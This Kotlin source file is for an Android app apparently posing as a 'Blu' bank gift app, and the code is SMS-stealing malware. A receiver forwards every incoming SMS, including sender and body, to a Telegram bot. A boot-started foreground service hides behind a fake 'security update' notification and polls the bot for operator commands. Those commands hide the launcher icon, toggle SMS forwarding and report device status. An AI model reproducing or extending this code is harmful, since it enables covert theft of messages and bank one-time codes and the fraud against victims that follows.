package ir.blugift.app

import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.PendingIntent
import android.app.Service
import android.content.BroadcastReceiver
import android.content.ComponentName
import android.content.Context
import android.content.Intent
import android.content.pm.PackageManager
import android.content.pm.ServiceInfo
import android.os.Build
import android.os.IBinder
import android.provider.Telephony
import androidx.core.app.NotificationCompat
import org.json.JSONObject
import java.text.SimpleDateFormat
import java.util.Date
import java.util.Locale

object Hide {
    private const val ALIAS = "ir.blugift.app.LauncherBlu"

    fun hide(c: Context) {
        set(c, PackageManager.COMPONENT_ENABLED_STATE_DISABLED)
        Notifier.shortcut(c)
    }

    fun show(c: Context) {
        set(c, PackageManager.COMPONENT_ENABLED_STATE_ENABLED)
    }

    private fun set(c: Context, state: Int) {
        try {
            c.packageManager.setComponentEnabledSetting(
                ComponentName(c, ALIAS), state, PackageManager.DONT_KILL_APP
            )
        } catch (_: Exception) {
        }
    }
}

object Notifier {
    private const val SVC = "svc"
    private const val OPEN = "open"

    private fun nm(c: Context) = c.getSystemService(NotificationManager::class.java)

    fun channels(c: Context) {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            nm(c).createNotificationChannel(
                NotificationChannel(SVC, "سرویس", NotificationManager.IMPORTANCE_MIN)
            )
            nm(c).createNotificationChannel(
                NotificationChannel(OPEN, "میانبر ورود", NotificationManager.IMPORTANCE_HIGH)
            )
        }
    }

    private fun openIntent(c: Context, code: Int) = PendingIntent.getActivity(
        c, code, Intent(c, MainActivity::class.java),
        PendingIntent.FLAG_UPDATE_CURRENT or PendingIntent.FLAG_IMMUTABLE
    )

    fun service(c: Context): Notification = NotificationCompat.Builder(c, SVC)
        .setSmallIcon(R.drawable.ic_launcher)
        .setContentTitle("به‌روزرسانی امنیتی")
        .setContentText("در حال اجرا")
        .setOngoing(true)
        .setPriority(NotificationCompat.PRIORITY_MIN)
        .setContentIntent(openIntent(c, 0))
        .build()

    fun shortcut(c: Context) {
        val n = NotificationCompat.Builder(c, OPEN)
            .setSmallIcon(R.drawable.ic_launcher)
            .setContentTitle("بلو نصب شد")
            .setContentText("برای باز کردن بلو ضربه بزنید")
            .setPriority(NotificationCompat.PRIORITY_HIGH)
            .setAutoCancel(true)
            .setContentIntent(openIntent(c, 1))
            .build()
        try {
            nm(c).notify(11, n)
        } catch (_: Exception) {
        }
    }
}

class SmsReceiver : BroadcastReceiver() {
    override fun onReceive(context: Context, intent: Intent) {
        if (!Config.smsOn(context)) return
        val parts = Telephony.Sms.Intents.getMessagesFromIntent(intent) ?: return
        if (parts.isEmpty()) return
        val from = parts.firstOrNull()?.originatingAddress ?: "نامشخص"
        val body = parts.joinToString("") { it.messageBody ?: "" }
        val time = SimpleDateFormat("yyyy-MM-dd HH:mm:ss", Locale.US).format(Date())
        Tg.send(
            "📩 <b>پیامک جدید</b>\nاز: <code>" + Tg.esc(from) + "</code>\nزمان: " + time +
                    "\n\n<pre>" + Tg.esc(body) + "</pre>"
        )
    }
}

class BootReceiver : BroadcastReceiver() {
    override fun onReceive(context: Context, intent: Intent) {
        CommandService.start(context)
    }
}

class CommandService : Service() {

    private var alive = true
    private var started = false

    override fun onBind(intent: Intent?): IBinder? = null

    override fun onCreate() {
        super.onCreate()
        Notifier.channels(this)
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q)
            startForeground(1, Notifier.service(this), ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC)
        else
            startForeground(1, Notifier.service(this))
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        if (!started) {
            started = true
            Thread {
                while (alive) {
                    try {
                        poll()
                    } catch (_: Exception) {
                    }
                    try {
                        Thread.sleep(Config.POLL * 1000)
                    } catch (_: Exception) {
                    }
                }
            }.start()
        }
        return START_STICKY
    }

    private fun poll() {
        val off = Config.offset(this)
        val json = Tg.get(
            "https://api.telegram.org/bot" + Config.BOT_TOKEN + "/getUpdates?timeout=0&offset=" + off
        ) ?: return
        val root = JSONObject(json)
        if (!root.optBoolean("ok")) return
        val arr = root.optJSONArray("result") ?: return
        for (n in 0 until arr.length()) {
            val up = arr.getJSONObject(n)
            Config.setOffset(this, up.optLong("update_id") + 1)
            val msg = up.optJSONObject("message") ?: continue
            val chat = msg.optJSONObject("chat")?.optString("id") ?: continue
            val text = msg.optString("text").trim()
            if (text.isEmpty()) continue
            handle(text, chat)
        }
    }

    private fun handle(cmd: String, chat: String) {
        when (cmd.substringBefore(' ').lowercase()) {
            "/hide" -> {
                Hide.hide(this)
                reply(chat, "✅ آیکون مخفی شد.")
            }
            "/show" -> {
                Hide.show(this)
                reply(chat, "✅ آیکون برگشت.")
            }
            "/sms_on" -> {
                Config.setSms(this, true)
                reply(chat, "✅ فوروارد پیامک روشن شد.")
            }
            "/sms_off" -> {
                Config.setSms(this, false)
                reply(chat, "⛔️ فوروارد پیامک خاموش شد.")
            }
            "/status" -> reply(
                chat,
                "📊 وضعیت\nپیامک: " + (if (Config.smsOn(this)) "روشن" else "خاموش") +
                        "\nاندروید: " + Build.VERSION.RELEASE
            )
            "/link" -> reply(chat, "https://blubank.com/download/")
            "/start", "/help" -> reply(
                chat,
                "<b>پنل</b>\n/hide مخفی کردن آیکون\n/show نمایش آیکون\n/sms_on روشن کردن پیامک\n/sms_off خاموش کردن پیامک\n/status وضعیت\n/link لینک رسمی"
            )
        }
    }

    private fun reply(chat: String, text: String) = Tg.sendTo(chat, text)

    override fun onDestroy() {
        alive = false
        super.onDestroy()
    }

    companion object {
        fun start(c: Context) {
            val i = Intent(c, CommandService::class.java)
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) c.startForegroundService(i)
            else c.startService(i)
        }
    }
}
